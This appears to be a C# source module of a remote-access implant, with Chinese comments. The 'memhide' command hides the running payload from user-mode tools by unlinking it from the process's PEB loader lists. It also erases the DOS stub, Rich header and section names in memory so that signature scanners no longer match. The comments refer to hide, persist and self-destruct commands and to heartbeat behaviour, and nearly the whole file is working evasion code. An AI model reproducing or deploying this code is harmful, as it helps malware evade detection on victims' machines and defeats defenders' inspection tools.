//
// 内存里的存在感抹除。
//
// 两件事，各解决一个具体问题：
//
// ① 从 LDR 链表摘掉自己（Unlink）
//    用户态所有模块枚举——tasklist /m、Process Hacker 的模块页、
//    Get-Process -Module、CreateToolhelp32Snapshot、EnumProcessModules——
//    走的都是 PEB->Ldr 那三条链。链上没有你，这些工具就报不出你。
//    但内核里那块内存还在 VadRoot 上挂着，驱动级 EDR 照样看得见。
//    这招骗用户态，不骗内核，和 PEB 改名是同一个层级的手段。
//
// ② 擦 PE 头里的非关键区（Scrub）
//    托管进程不能整块清头：CLR 要用节表的地址/大小把 IL 的 RVA 换算成
//    文件偏移，头一没，第一次惰性 JIT 就死在那儿——YjEvasion.ADump 的
//    注释里记过这个坑，症状是进程假活：TCP 通、心跳在、命令全不执行。
//    所以只擦三块对 CLR 没意义、对扫描器有意义的：
//      · DOS 头里那堆 DOS 时代的字段（0x02..0x3C）
//      · DOS stub 正文和 Rich 头（0x40..e_lfanew）
//      · 各节表项的名字（.text / .rsrc 这些）
//    擦完还剩 MZ 和 PE 签名，结构上仍是个能解析的 PE，
//    但按节名和 stub 字符串做指纹的规则已经对不上了。
//
// 顺序：先把自身路径钉死再摘链。摘完之后 Process.GetCurrentProcess().MainModule
// 就废了，SelfPath() 返回空串，hide / persist / selfdestruct 会静默失效。
//
// 语言限制：csc 4.0 只到 C# 5，禁 async/await、字符串插值、nameof、表达式体成员。

using System;
using System.Collections.Generic;
using System.Runtime.InteropServices;
using System.Text;

namespace Yj
{
    public static class MemHide
    {
        // ========================================================= P/Invoke ==
        [DllImport("kernel32")]
        static extern IntPtr GetCurrentProcess();

        [DllImport("ntdll")]
        static extern int NtQueryInformationProcess(IntPtr h, int cls, byte[] buf,
                                                    int len, out int ret);

        [DllImport("kernel32", SetLastError = true)]
        static extern bool VirtualProtect(IntPtr addr, UIntPtr size,
                                          uint newProtect, out uint oldProtect);

        // ============================================================ 助手 ==
        static bool Is64 { get { return IntPtr.Size == 8; } }

        // x64 / x86 两套偏移。载荷是 anycpu，64 位系统上跑起来就是 64 位进程，
        // 但被 32 位宿主拉起（比如某些注入场景）时是 32 位，两条都得对。
        //
        //   PEB            x64: +0x10 ImageBaseAddress  +0x18 Ldr
        //                  x86: +0x08 ImageBaseAddress  +0x0C Ldr
        //   PEB_LDR_DATA   三条链头      x64: +0x10 / +0x20 / +0x30
        //                                x86: +0x0C / +0x14 / +0x1C
        //   LDR_DATA_TABLE 三个链节点    x64: +0x00 / +0x10 / +0x20
        //                                x86: +0x00 / +0x08 / +0x10
        //                  DllBase       x64: +0x30   x86: +0x18
        static int OffImageBase { get { return Is64 ? 0x10 : 0x08; } }
        static int OffLdr { get { return Is64 ? 0x18 : 0x0C; } }
        static int OffLdrHead { get { return Is64 ? 0x10 : 0x0C; } }
        static int OffDllBase { get { return Is64 ? 0x30 : 0x18; } }

        static int[] NodeOffs()
        {
            if (Is64) return new int[] { 0x00, 0x10, 0x20 };
            return new int[] { 0x00, 0x08, 0x10 };
        }

        static string[] ListNames()
        {
            return new string[] { "InLoadOrder", "InMemoryOrder", "InInitOrder" };
        }

        static long Rd(long addr)
        {
            if (addr == 0) return 0;
            if (Is64) return Marshal.ReadInt64((IntPtr)addr);
            return (long)Marshal.ReadInt32((IntPtr)addr);
        }

        static void Wr(long addr, long v)
        {
            if (addr == 0) return;
            if (Is64) { Marshal.WriteInt64((IntPtr)addr, v); return; }
            Marshal.WriteInt32((IntPtr)addr, (int)v);
        }

        static long PebAddr()
        {
            byte[] pbi = new byte[48];
            int ret;
            int st = NtQueryInformationProcess(GetCurrentProcess(), 0, pbi, pbi.Length, out ret);
            if (st != 0) return 0;
            // PROCESS_BASIC_INFORMATION.PebBaseAddress 在 +8（x86 是 +4）
            if (Is64) return BitConverter.ToInt64(pbi, 8);
            return (long)BitConverter.ToInt32(pbi, 4);
        }

        static long LdrAddr(long peb)
        {
            if (peb == 0) return 0;
            return Rd(peb + OffLdr);
        }

        static long ImageBase(long peb)
        {
            if (peb == 0) return 0;
            return Rd(peb + OffImageBase);
        }

        // 摘链之后留着这几个地址，relink 用。摘了就再也找不到节点了：
        // 链上没了，节点自己也自环了，只能靠记下来的指针回去。
        static bool _unlinked = false;
        static long _peb = 0;
        static long _selfBase = 0;

        // ========================================================= 摘链 ==
        /// <summary>
        /// 把本模块的 LDR_DATA_TABLE_ENTRY 从三条链上摘掉。
        ///
        /// 三条链挂的是同一个 entry，只是从 entry 的不同偏移起步：
        /// InLoadOrder 从 +0x00、InMemoryOrder 从 +0x10、InInitOrder 从 +0x20
        /// （x64）。所以节点指针各不相同，DllBase 的偏移要按节点反推，
        /// 不能一律 +0x30——拿 InMemoryOrder 的节点 +0x30 读到的是
        /// FullDllName，比出来的永远是 false，链上一项都摘不掉。
        ///
        /// 摘完把节点自己的 Flink/Blink 指回自己。万一还有谁握着这个节点
        /// 指针往下走，绕一圈只会回到自己，不会踩到已释放的内存。
        /// </summary>
        public static string Unlink()
        {
            var sb = new StringBuilder();
            long peb = PebAddr();
            if (peb == 0) return "[FAIL] 拿不到 PEB（NtQueryInformationProcess 失败）\n";
            long ldr = LdrAddr(peb);
            if (ldr == 0) return "[FAIL] PEB.Ldr 为空，loader 还没跑起来\n";
            long self = ImageBase(peb);
            if (self == 0) return "[FAIL] PEB.ImageBaseAddress 为空\n";

            _peb = peb;
            _selfBase = self;
            _nodes = new long[3];

            int[] nodeOffs = NodeOffs();
            string[] names = ListNames();
            int total = 0;

            for (int i = 0; i < nodeOffs.Length; i++)
            {
                int nodeOff = nodeOffs[i];
                long head = ldr + OffLdrHead + nodeOff;
                long cur = Rd(head);
                int guard = 0;
                bool hit = false;

                while (cur != 0 && cur != head && guard++ < 2048)
                {
                    long next = Rd(cur);
                    long dll = Rd(cur + OffDllBase - nodeOff);
                    if (dll == self)
                    {
                        long f = Rd(cur);
                        long b = Rd(cur + IntPtr.Size);
                        Wr(b, f);                        // 前一项的 Flink ← 后一项
                        if (Is64) Wr(f + 8, b);          // 后一项的 Blink ← 前一项
                        else Wr(f + 4, b);
                        Wr(cur, cur);                    // 节点自环，别留悬空指针
                        if (Is64) Wr(cur + 8, cur);
                        else Wr(cur + 4, cur);
                        _nodes[i] = cur;                 // relink 要用，链上已经找不回来了
                        hit = true;
                        total++;
                    }
                    cur = next;
                    if (hit) break;                      // 每条链里只可能出现一次
                }

                if (hit)
                    sb.Append("[OK]   ").Append(names[i]).Append(" 已摘除\n");
                else
                    sb.Append("[----] ").Append(names[i]).Append(" 里没有本模块（可能已摘过）\n");
            }

            _unlinked = total > 0;
            if (total > 0)
            {
                sb.Append("[OK]   共摘除 ").Append(total).Append(" 条链，base = 0x")
                  .Append(self.ToString("X")).Append("\n");
                sb.Append("       tasklist /m、Process Hacker 模块页、Get-Process -Module\n");
                sb.Append("       现在都看不到本进程的这个模块。内核里那块内存仍在。\n");
            }
            return sb.ToString();
        }

        /// <summary>摘链的反向操作：把节点接回三条链的尾部。调完模块重新可见。</summary>
        public static string Relink()
        {
            if (!_unlinked) return "[----] 没有摘过链，无需恢复\n";
            long ldr = LdrAddr(_peb);
            if (ldr == 0) return "[FAIL] PEB.Ldr 读不到了\n";

            int[] nodeOffs = NodeOffs();
            string[] names = ListNames();
            var sb = new StringBuilder();

            for (int i = 0; i < nodeOffs.Length; i++)
            {
                int nodeOff = nodeOffs[i];
                long head = ldr + OffLdrHead + nodeOff;
                long node = 0;

                // 节点地址 = entry + nodeOff，而 entry 在链上已经找不回来了，
                // 所以摘链时顺手记进 _nodes。没有它就只能靠扫内存找 entry，
                // 代价太大，不值得。
                node = _nodes[i];
                if (node == 0) { sb.Append("[WARN] ").Append(names[i]).Append(" 没记到节点地址\n"); continue; }

                long tail = Rd(head + (Is64 ? 8 : 4));   // head->Blink = 尾项
                if (tail == 0) { sb.Append("[WARN] ").Append(names[i]).Append(" 链头坏了\n"); continue; }

                Wr(node, head);                       // node->Flink = head
                if (Is64) Wr(node + 8, tail); else Wr(node + 4, tail);
                Wr(tail, node);                       // tail->Flink = node
                if (Is64) Wr(head + 8, node); else Wr(head + 4, node);
                sb.Append("[OK]   ").Append(names[i]).Append(" 已接回链尾\n");
            }

            _unlinked = false;
            return sb.ToString();
        }

        static long[] _nodes = new long[3];

        // ========================================================= 擦头 ==
        /// <summary>
        /// 擦 PE 头里的非关键区。CLR 需要的字段一个不碰。
        ///
        /// 具体擦三块：
        ///   0x02..0x3C     DOS 头的 DOS 时代字段（e_cblp / e_cp / e_crlc …）
        ///   0x40..e_lfanew DOS stub 正文 + Rich 头（"This program cannot be
        ///                  run in DOS mode" 和那段编译器版本指纹都在这儿）
        ///   节表项的名字   每项开头 8 字节，.text / .rsrc / .reloc
        ///
        /// 保留：MZ、e_lfanew、PE\0\0 签名、COFF 头、可选头（含数据目录，
        /// 尤其第 14 项 CLI 头）、节表的 VirtualAddress / PointerToRawData /
        /// SizeOfRawData / Characteristics。这些是 CLR 换算 IL 地址的唯一依据。
        /// </summary>
        public static string Scrub()
        {
            var sb = new StringBuilder();
            long peb = PebAddr();
            if (peb == 0) return "[FAIL] 拿不到 PEB\n";
            long baseAddr = ImageBase(peb);
            if (baseAddr == 0) return "[FAIL] 拿不到映像基址\n";

            uint old;
            if (!VirtualProtect((IntPtr)baseAddr, (UIntPtr)0x1000, 0x04, out old))
            {
                // 0x04 = PAGE_READWRITE
                return "[FAIL] VirtualProtect 头页失败 (err " +
                       Marshal.GetLastWin32Error() + ")\n";
            }
            try
            {
                int peOff = Marshal.ReadInt32((IntPtr)(baseAddr + 0x3C));
                if (peOff <= 0 || peOff > 0xF00)
                    return "[FAIL] e_lfanew 异常: 0x" + peOff.ToString("X") + "\n";

                // ① DOS 头里 0x02..0x3C
                for (int i = 0x02; i < 0x3C; i++)
                    Marshal.WriteByte((IntPtr)(baseAddr + i), 0);
                sb.Append("[OK]   DOS 头 0x02..0x3C 已清零\n");

                // ② DOS stub + Rich 头
                int stub = 0;
                for (long i = 0x40; i < peOff; i++)
                {
                    if (Marshal.ReadByte((IntPtr)(baseAddr + i)) == 0) continue;
                    Marshal.WriteByte((IntPtr)(baseAddr + i), 0);
                    stub++;
                }
                sb.Append("[OK]   DOS stub / Rich 头 ").Append(peOff - 0x40)
                  .Append(" 字节已清（其中 ").Append(stub).Append(" 字节原非零）\n");

                // ③ 节表项名字
                int nsec = Marshal.ReadInt16((IntPtr)(baseAddr + peOff + 6));
                int optSz = Marshal.ReadInt16((IntPtr)(baseAddr + peOff + 20));
                long secTab = baseAddr + peOff + 24 + optSz;
                int cleared = 0;
                for (int i = 0; i < nsec && i < 96; i++)
                {
                    long ent = secTab + i * 40;
                    for (int k = 0; k < 8; k++)
                    {
                        if (Marshal.ReadByte((IntPtr)(ent + k)) == 0) continue;
                        Marshal.WriteByte((IntPtr)(ent + k), 0);
                        cleared++;
                    }
                }
                sb.Append("[OK]   ").Append(nsec).Append(" 个节表项的名字已清（")
                  .Append(cleared).Append(" 字节）\n");

                // 顺手确认一下关键结构还在：CLI 头的数据目录不能是空的，
                // 空了说明要么擦错了，要么本来就不是托管映像。
                // 可选头的宽度要按映像自己的 Magic 判，不能按进程位宽：
                // AnyCPU 编出来的是 PE32（0x10B），哪怕跑在 64 位进程里。
                // 按进程位宽猜会读偏 16 字节，读到的是一堆不相干的 RVA。
                int magic = Marshal.ReadInt16((IntPtr)(baseAddr + peOff + 24));
                int ddBase = peOff + 24 + (magic == 0x20B ? 112 : 96);
                int cliRva = Marshal.ReadInt32((IntPtr)(baseAddr + ddBase + 14 * 8));
                sb.Append(cliRva > 0
                    ? "[OK]   CLI 头 RVA = 0x" + cliRva.ToString("X") + "（元数据可寻址，JIT 不受影响）\n"
                    : "[WARN] CLI 头 RVA 为 0，这不是托管映像？\n");
            }
            finally
            {
                uint tmp;
                VirtualProtect((IntPtr)baseAddr, (UIntPtr)0x1000, old, out tmp);
            }
            return sb.ToString();
        }

        // ========================================================= 自检 ==
        /// <summary>看三条链上现在还能不能找到自己。返回可见模块总数。</summary>
        public static string Status()
        {
            var sb = new StringBuilder();
            long peb = PebAddr();
            if (peb == 0) return "[FAIL] 拿不到 PEB\n";
            long ldr = LdrAddr(peb);
            if (ldr == 0) return "[FAIL] PEB.Ldr 为空\n";
            long self = ImageBase(peb);

            sb.Append("自身基址     : 0x").Append(self.ToString("X")).Append("\n");
            sb.Append("位宽         : ").Append(Is64 ? "64" : "32").Append(" 位\n");
            sb.Append("摘链状态     : ").Append(_unlinked ? "已摘" : "未摘").Append("\n");

            int[] nodeOffs = NodeOffs();
            string[] names = ListNames();
            for (int i = 0; i < nodeOffs.Length; i++)
            {
                int nodeOff = nodeOffs[i];
                long head = ldr + OffLdrHead + nodeOff;
                long cur = Rd(head);
                int n = 0, guard = 0;
                bool seen = false;
                while (cur != 0 && cur != head && guard++ < 4096)
                {
                    long dll = Rd(cur + OffDllBase - nodeOff);
                    if (dll == self) seen = true;
                    n++;
                    cur = Rd(cur);
                }
                sb.Append(names[i].PadRight(13)).Append(": ")
                  .Append(n).Append(" 项，本模块")
                  .Append(seen ? "可见" : "不可见").Append("\n");
            }
            return sb.ToString();
        }

        // ========================================================= 命令 ==
        /// <summary>
        /// memhide [action=unlink|relink|scrub|status|all]
        ///
        /// 默认 all = 先钉路径，再擦头，最后摘链。擦头放摘链前面是有意的：
        /// 摘链之后 Process.MainModule 就废了，虽然擦头只认 PEB 基址不认模块
        /// 枚举，但万一中途哪步要拿路径，先做完更省事。
        /// </summary>
        public static void Cmd(Dictionary<string, object> args, Executor.EmitFn emit)
        {
            string a = S(args, "action", "all").ToLowerInvariant();
            var sb = new StringBuilder();
            sb.Append("===== 内存隐藏 =====\n");

            // 路径先钉死。摘完链 SelfPath() 拿不到东西，
            // 后面 hide / persist / selfdestruct 全要静默失效。
            try
            {
                if (Executor.SelfCached.Length == 0)
                    Executor.SelfCached = Util.SelfPath();
                if (Executor.SelfCached.Length > 0)
                    sb.Append("路径已钉死   : ").Append(Executor.SelfCached).Append("\n");
            }
            catch (Exception) { }

            if (a == "status")
            {
                sb.Append(Status());
                W(emit, sb.ToString());
                return;
            }
            if (a == "relink")
            {
                sb.Append(Relink());
                W(emit, sb.ToString());
                return;
            }

            if (a == "all" || a == "scrub")
            {
                sb.Append("--- PE 头 ---\n");
                sb.Append(Scrub());
            }
            if (a == "all" || a == "unlink")
            {
                sb.Append("--- LDR 链 ---\n");
                sb.Append(Unlink());
            }
            if (a == "all" || a == "scrub" || a == "unlink")
            {
                sb.Append("--- 复查 ---\n");
                sb.Append(Status());
            }
            W(emit, sb.ToString());
        }

        static string S(Dictionary<string, object> a, string k, string dflt)
        {
            object v;
            if (a != null && a.TryGetValue(k, out v) && v != null) return v.ToString();
            return dflt;
        }

        static void W(Executor.EmitFn emit, string s)
        {
            emit(Encoding.UTF8.GetBytes(s), true, 0);
        }
    }
}
